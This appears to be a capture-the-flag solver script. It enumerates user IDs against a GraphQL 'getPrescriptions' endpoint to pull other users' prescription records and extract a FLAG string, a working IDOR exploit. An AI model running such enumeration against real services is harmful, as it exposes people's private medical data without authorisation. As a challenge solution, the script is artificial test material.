import sys, re, json, urllib.request
base = sys.argv[1].rstrip('/')
for uid in range(1, 10):
    q = {'query': '{ getPrescriptions(userId: %d) { id prescriptionDetails flag } }' % uid}
    req = urllib.request.Request(base + '/graphql', json.dumps(q).encode(), {'Content-Type': 'application/json'})
    body = urllib.request.urlopen(req).read().decode()
    m = re.search(r'FLAG\{[^}]+\}', body)
    if m:
        print(m.group(0)); sys.exit(0)
print('no flag'); sys.exit(1)
